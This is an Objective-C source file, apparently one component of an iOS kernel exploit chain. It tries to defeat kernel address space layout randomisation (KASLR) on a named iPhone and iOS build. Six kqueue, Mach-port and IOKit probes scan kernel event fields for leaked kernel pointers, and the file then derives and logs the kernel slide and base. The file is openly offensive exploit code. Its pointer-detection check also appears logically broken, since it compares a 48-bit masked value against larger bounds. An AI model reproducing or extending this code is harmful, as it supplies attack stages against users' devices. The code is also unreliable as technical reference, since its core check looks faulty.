#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <os/log.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <mach/message.h>
#import <sys/event.h>
#import <sys/time.h>
#import <signal.h>
#import <unistd.h>
#import <spawn.h>

#include "kqueue_leak.h"
#include "crash_guard.h"
#include "sptm_compat.h"

#define kIOMasterPortDefault kIOMainPortDefault

#define KQLOG(r, fmt, ...) do { \
    SPTM_LOG("[KASLR-KQ] " fmt, ##__VA_ARGS__); \
    if ((r)->logbuf_len < KQ_LEAK_LOG_SIZE - 1) { \
        int _n = snprintf((r)->logbuf + (r)->logbuf_len, \
                          KQ_LEAK_LOG_SIZE - (size_t)(r)->logbuf_len, \
                          "[KASLR-KQ] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _avail = (int)(KQ_LEAK_LOG_SIZE - 1 - (size_t)(r)->logbuf_len); \
            (r)->logbuf_len += (_n < _avail) ? _n : _avail; \
        } \
    } \
} while (0)

#pragma mark - Kernel Pointer Detection

static bool is_kptr(uint64_t val) {
    if (val == 0 || val == (uint64_t)-1) return false;
    uint16_t top = (val >> 48) & 0xFFFF;
    if (top == 0xFFFF) {
        uint64_t unslid = val & 0x0000FFFFFFFFFFFF;
        return (unslid >= 0xFFFFF00000000ULL && unslid <= 0xFFFFF80000000ULL);
    }
    return false;
}

static uint64_t extract_kslide(uint64_t kptr) {
    uint64_t KERNEL_BASE_UNSLID = 0xFFFFFFF007004000ULL;
    uint64_t masked = kptr & ~0xFFFF000000000000ULL;
    masked |= 0xFFFFF00000000000ULL;
    if (masked < KERNEL_BASE_UNSLID) return 0;
    uint64_t slide = (masked - KERNEL_BASE_UNSLID) & ~0x3FFFULL;
    if (slide > 0x0000000020000000ULL) return 0;
    return slide;
}

static bool try_leak(kqueue_leak_result_t *r, uint64_t val, const char *src) {
    if (!is_kptr(val)) return false;
    uint64_t slide = extract_kslide(val);
    if (slide == 0) return false;
    KQLOG(r, "LEAK via %s: ptr=0x%llx slide=0x%llx",
          src, (unsigned long long)val, (unsigned long long)slide);
    r->kaslr_defeated = true;
    r->leaked_ptr = val;
    r->kernel_slide = slide;
    r->kernel_base = 0xFFFFFFF007004000ULL + slide;
    strlcpy(r->source, src, sizeof(r->source));
    return true;
}

#pragma mark - Probe 1: EVFILT_MACHPORT

static bool probe_evfilt_machport(kqueue_leak_result_t *r) {
    KQLOG(r, "[1/6] EVFILT_MACHPORT...");
    r->probes_tried++;

    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(),
                                          MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        KQLOG(r, "  mach_port_allocate failed: 0x%x", kr);
        return false;
    }

    kr = mach_port_insert_right(mach_task_self(), port, port,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        mach_port_deallocate(mach_task_self(), port);
        return false;
    }

    // Send a simple (non-complex) message so the port has data.
    // Complex messages with port descriptors (e.g. task_self) trigger
    // security traps on iOS 27.x and block in mach_msg2_trap.
    struct {
        mach_msg_header_t header;
        uint64_t          payload[2];
    } msg = {0};
    msg.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    msg.header.msgh_size = sizeof(msg);
    msg.header.msgh_remote_port = port;
    msg.header.msgh_local_port = MACH_PORT_NULL;
    msg.header.msgh_id = 0x41414141;
    msg.payload[0] = 0xCAFEBABECAFEBABEULL;
    msg.payload[1] = 0xDEADFACEDEADFACEULL;

    int kq = kqueue();
    if (kq < 0) {
        mach_port_deallocate(mach_task_self(), port);
        return false;
    }

    kr = mach_msg(&msg.header, MACH_SEND_MSG | MACH_SEND_TIMEOUT,
                  sizeof(msg), 0, MACH_PORT_NULL,
                  100, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        KQLOG(r, "  MACHPORT send failed: 0x%x", kr);
        close(kq);
        mach_port_deallocate(mach_task_self(), port);
        return false;
    }

    struct kevent64_s ev = {0};
    ev.ident = port;
    ev.filter = EVFILT_MACHPORT;
    ev.flags = EV_ADD | EV_ENABLE;
    ev.fflags = 0;  // NO MACH_RCV_MSG — inline receive with ext[0]=0 causes SIGKILL on 27.x

    struct kevent64_s out = {0};
    struct timespec ts = {.tv_sec = 0, .tv_nsec = 50000000};

    int n = kevent64(kq, &ev, 1, &out, 1, 0, &ts);
    if (n >= 1 && !(out.flags & EV_ERROR)) {
        r->probes_with_data++;
        KQLOG(r, "  MACHPORT: ident=0x%llx data=0x%llx udata=0x%llx "
              "ext[0]=0x%llx ext[1]=0x%llx fflags=0x%x",
              (unsigned long long)out.ident,
              (unsigned long long)out.data,
              (unsigned long long)out.udata,
              (unsigned long long)out.ext[0],
              (unsigned long long)out.ext[1],
              out.fflags);

        if (try_leak(r, (uint64_t)out.ident, "MACHPORT.ident")) goto found;
        if (try_leak(r, (uint64_t)out.data, "MACHPORT.data")) goto found;
        if (try_leak(r, (uint64_t)out.udata, "MACHPORT.udata")) goto found;
        if (try_leak(r, (uint64_t)out.ext[0], "MACHPORT.ext0")) goto found;
        if (try_leak(r, (uint64_t)out.ext[1], "MACHPORT.ext1")) goto found;
    } else {
        KQLOG(r, "  MACHPORT: kevent64 returned %d (errno=%d flags=0x%x)", n, errno,
              n >= 1 ? out.flags : 0);
    }

    close(kq);
    mach_port_deallocate(mach_task_self(), port);
    return false;

found:
    close(kq);
    mach_port_deallocate(mach_task_self(), port);
    return true;
}

#pragma mark - Probe 2: EVFILT_PROC

static bool probe_evfilt_proc(kqueue_leak_result_t *r) {
    KQLOG(r, "[2/6] EVFILT_PROC — SKIPPED (NOTE_EXIT+SIGUSR1 triggers Mach exception on 27.x)");
    r->probes_tried++;
    return false;
}

#pragma mark - Probe 3: EVFILT_TIMER

static bool probe_evfilt_timer(kqueue_leak_result_t *r) {
    KQLOG(r, "[3/6] EVFILT_TIMER...");
    r->probes_tried++;

    int kq = kqueue();
    if (kq < 0) return false;

    struct kevent64_s ev = {0};
    ev.ident = 0xDEAD;
    ev.filter = EVFILT_TIMER;
    ev.flags = EV_ADD | EV_ENABLE | EV_ONESHOT;
    ev.data = 1; // 1ms timer
    ev.fflags = NOTE_NSECONDS;
    ev.data = 1000000; // 1ms in ns

    struct kevent64_s out = {0};
    struct timespec ts = {.tv_sec = 0, .tv_nsec = 50000000}; // 50ms

    kevent64(kq, &ev, 1, NULL, 0, 0, NULL);
    usleep(5000); // let timer fire

    int n = kevent64(kq, NULL, 0, &out, 1, 0, &ts);
    if (n >= 1) {
        r->probes_with_data++;
        KQLOG(r, "  TIMER: ident=0x%llx data=0x%llx udata=0x%llx "
              "ext[0]=0x%llx ext[1]=0x%llx",
              (unsigned long long)out.ident,
              (unsigned long long)out.data,
              (unsigned long long)out.udata,
              (unsigned long long)out.ext[0],
              (unsigned long long)out.ext[1]);

        if (try_leak(r, (uint64_t)out.ident, "TIMER.ident")) goto found;
        if (try_leak(r, (uint64_t)out.data, "TIMER.data")) goto found;
        if (try_leak(r, (uint64_t)out.ext[0], "TIMER.ext0")) goto found;
        if (try_leak(r, (uint64_t)out.ext[1], "TIMER.ext1")) goto found;
    } else {
        KQLOG(r, "  TIMER: kevent64 returned %d", n);
    }

    close(kq);
    return false;
found:
    close(kq);
    return true;
}

#pragma mark - Probe 4: EVFILT_READ (pipe)

static bool probe_evfilt_read_pipe(kqueue_leak_result_t *r) {
    KQLOG(r, "[4/6] EVFILT_READ (pipe)...");
    r->probes_tried++;

    int fds[2];
    if (pipe(fds) < 0) return false;

    char buf[4096];
    memset(buf, 'A', sizeof(buf));
    write(fds[1], buf, sizeof(buf));

    int kq = kqueue();
    if (kq < 0) {
        close(fds[0]); close(fds[1]);
        return false;
    }

    struct kevent64_s ev = {0};
    ev.ident = fds[0];
    ev.filter = EVFILT_READ;
    ev.flags = EV_ADD | EV_ENABLE;

    struct kevent64_s out = {0};
    struct timespec ts = {.tv_sec = 0, .tv_nsec = 10000000};

    int n = kevent64(kq, &ev, 1, &out, 1, 0, &ts);
    if (n >= 1 && !(out.flags & EV_ERROR)) {
        r->probes_with_data++;
        KQLOG(r, "  PIPE: ident=0x%llx data=0x%llx udata=0x%llx "
              "ext[0]=0x%llx ext[1]=0x%llx",
              (unsigned long long)out.ident,
              (unsigned long long)out.data,
              (unsigned long long)out.udata,
              (unsigned long long)out.ext[0],
              (unsigned long long)out.ext[1]);

        if (try_leak(r, (uint64_t)out.data, "PIPE.data")) goto found;
        if (try_leak(r, (uint64_t)out.udata, "PIPE.udata")) goto found;
        if (try_leak(r, (uint64_t)out.ext[0], "PIPE.ext0")) goto found;
        if (try_leak(r, (uint64_t)out.ext[1], "PIPE.ext1")) goto found;
    }

    close(kq);
    close(fds[0]); close(fds[1]);
    return false;
found:
    close(kq);
    close(fds[0]); close(fds[1]);
    return true;
}

#pragma mark - Probe 5: EVFILT_VNODE

static bool probe_evfilt_vnode(kqueue_leak_result_t *r) {
    KQLOG(r, "[5/6] EVFILT_VNODE...");
    r->probes_tried++;

    NSString *tmpPath = [NSTemporaryDirectory()
                         stringByAppendingPathComponent:@"kq_vnode_probe.tmp"];
    [@"probe" writeToFile:tmpPath atomically:YES
                 encoding:NSUTF8StringEncoding error:nil];

    int fd = open(tmpPath.UTF8String, O_RDONLY);
    if (fd < 0) return false;

    int kq = kqueue();
    if (kq < 0) {
        close(fd);
        return false;
    }

    struct kevent64_s ev = {0};
    ev.ident = fd;
    ev.filter = EVFILT_VNODE;
    ev.flags = EV_ADD | EV_ENABLE | EV_CLEAR;
    ev.fflags = NOTE_DELETE | NOTE_WRITE | NOTE_EXTEND | NOTE_ATTRIB |
                NOTE_LINK | NOTE_RENAME | NOTE_REVOKE;

    struct kevent64_s out = {0};
    struct timespec ts = {.tv_sec = 0, .tv_nsec = 10000000};

    // Register first
    kevent64(kq, &ev, 1, NULL, 0, 0, NULL);

    // Trigger a modification
    int wfd = open(tmpPath.UTF8String, O_WRONLY | O_APPEND);
    if (wfd >= 0) {
        write(wfd, "x", 1);
        close(wfd);
    }
    usleep(5000);

    int n = kevent64(kq, NULL, 0, &out, 1, 0, &ts);
    if (n >= 1) {
        r->probes_with_data++;
        KQLOG(r, "  VNODE: ident=0x%llx data=0x%llx udata=0x%llx "
              "ext[0]=0x%llx ext[1]=0x%llx fflags=0x%x",
              (unsigned long long)out.ident,
              (unsigned long long)out.data,
              (unsigned long long)out.udata,
              (unsigned long long)out.ext[0],
              (unsigned long long)out.ext[1],
              out.fflags);

        if (try_leak(r, (uint64_t)out.data, "VNODE.data")) goto found;
        if (try_leak(r, (uint64_t)out.udata, "VNODE.udata")) goto found;
        if (try_leak(r, (uint64_t)out.ext[0], "VNODE.ext0")) goto found;
        if (try_leak(r, (uint64_t)out.ext[1], "VNODE.ext1")) goto found;
    } else {
        KQLOG(r, "  VNODE: kevent64 returned %d", n);
    }

    close(kq);
    close(fd);
    unlink(tmpPath.UTF8String);
    return false;
found:
    close(kq);
    close(fd);
    unlink(tmpPath.UTF8String);
    return true;
}

#pragma mark - Probe 6: IOKit Notification Port

static bool probe_iokit_notification(kqueue_leak_result_t *r) {
    KQLOG(r, "[6/6] IOKit notification port...");
    r->probes_tried++;

    mach_port_t notify_port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(),
                                          MACH_PORT_RIGHT_RECEIVE, &notify_port);
    if (kr != KERN_SUCCESS) return false;

    IONotificationPortRef np = IONotificationPortCreate(kIOMasterPortDefault);
    if (!np) {
        mach_port_deallocate(mach_task_self(), notify_port);
        return false;
    }

    mach_port_t mp = IONotificationPortGetMachPort(np);

    // Register for IOService matching notifications
    io_iterator_t iter = 0;
    CFMutableDictionaryRef match = IOServiceMatching("IOSurface");
    if (match) {
        kr = IOServiceAddMatchingNotification(np,
                                              kIOFirstMatchNotification,
                                              match,
                                              NULL, NULL,
                                              &iter);
        if (kr == KERN_SUCCESS && iter) {
            // Drain existing
            io_object_t obj;
            while ((obj = IOIteratorNext(iter))) IOObjectRelease(obj);
        }
    }

    // Monitor the notification port via kqueue
    int kq = kqueue();
    if (kq >= 0) {
        struct kevent64_s ev = {0};
        ev.ident = mp;
        ev.filter = EVFILT_MACHPORT;
        ev.flags = EV_ADD | EV_ENABLE;

        struct kevent64_s out = {0};
        struct timespec ts = {.tv_sec = 0, .tv_nsec = 50000000};

        int n = kevent64(kq, &ev, 1, &out, 1, 0, &ts);
        if (n >= 1 && !(out.flags & EV_ERROR)) {
            r->probes_with_data++;
            KQLOG(r, "  IOKIT_NOTIF: ident=0x%llx data=0x%llx "
                  "ext[0]=0x%llx ext[1]=0x%llx",
                  (unsigned long long)out.ident,
                  (unsigned long long)out.data,
                  (unsigned long long)out.ext[0],
                  (unsigned long long)out.ext[1]);

            if (try_leak(r, (uint64_t)out.ident, "IOKIT.ident")) goto found;
            if (try_leak(r, (uint64_t)out.data, "IOKIT.data")) goto found;
            if (try_leak(r, (uint64_t)out.ext[0], "IOKIT.ext0")) goto found;
            if (try_leak(r, (uint64_t)out.ext[1], "IOKIT.ext1")) goto found;
        }

        // Also try reading a raw mach_msg from the notification port
        struct {
            mach_msg_header_t header;
            uint8_t payload[1024];
        } raw_msg = {0};
        raw_msg.header.msgh_size = sizeof(raw_msg);
        raw_msg.header.msgh_local_port = mp;

        kr = mach_msg(&raw_msg.header,
                       MACH_RCV_MSG | MACH_RCV_TIMEOUT,
                       0, sizeof(raw_msg), mp, 50, MACH_PORT_NULL);
        if (kr == KERN_SUCCESS) {
            // Scan the raw message for kernel pointers
            uint64_t *scan = (uint64_t *)&raw_msg;
            size_t count = sizeof(raw_msg) / sizeof(uint64_t);
            for (size_t i = 0; i < count; i++) {
                if (try_leak(r, scan[i], "IOKIT.msg_body")) {
                    close(kq);
                    if (iter) IOObjectRelease(iter);
                    IONotificationPortDestroy(np);
                    return true;
                }
            }
            KQLOG(r, "  IOKIT msg: size=%u id=0x%x — scanned %zu qwords, no kptrs",
                  raw_msg.header.msgh_size, raw_msg.header.msgh_id, count);
        }

        close(kq);
    }

    if (iter) IOObjectRelease(iter);
    IONotificationPortDestroy(np);
    return false;

found:
    close(kq);
    if (iter) IOObjectRelease(iter);
    IONotificationPortDestroy(np);
    return true;
}

#pragma mark - Main Entry

uint64_t kaslr_probe_kqueue(kqueue_leak_result_t *r) {
    memset(r, 0, sizeof(*r));

    KQLOG(r, "=== KASLR kqueue/kevent probe (6 techniques) ===");
    KQLOG(r, "target: %s / iOS %s", "iPhone17,2", "27.0.1");

    struct { const char *name; bool (*fn)(kqueue_leak_result_t *); } probes[] = {
        {"evfilt_machport",    probe_evfilt_machport},
        {"evfilt_proc",        probe_evfilt_proc},
        {"evfilt_timer",       probe_evfilt_timer},
        {"evfilt_read_pipe",   probe_evfilt_read_pipe},
        {"evfilt_vnode",       probe_evfilt_vnode},
        {"iokit_notification", probe_iokit_notification},
    };
    int nprobes = sizeof(probes) / sizeof(probes[0]);

    for (int i = 0; i < nprobes; i++) {
        __block bool hit = false;
        const char *pname = probes[i].name;
        bool (*pfn)(kqueue_leak_result_t *) = probes[i].fn;
        guard_result_t gr = guarded_run(pname, 3000, ^{
            hit = pfn(r);
            return hit;
        });
        if (gr.timed_out) {
            KQLOG(r, "  %s: TIMEOUT (3s) — skipped", pname);
        } else if (gr.crashed) {
            KQLOG(r, "  %s: CAUGHT signal %d — skipped", pname, gr.signal_caught);
        } else if (hit) {
            goto done;
        }
    }

    KQLOG(r, "all 6 kqueue probes failed — 0 kernel pointers found");
    KQLOG(r, "probes_tried=%d probes_with_data=%d",
          r->probes_tried, r->probes_with_data);
    return 0;

done:
    KQLOG(r, "KASLR DEFEATED: slide=0x%llx base=0x%llx via %s",
          (unsigned long long)r->kernel_slide,
          (unsigned long long)r->kernel_base,
          r->source);
    return r->kernel_slide;
}
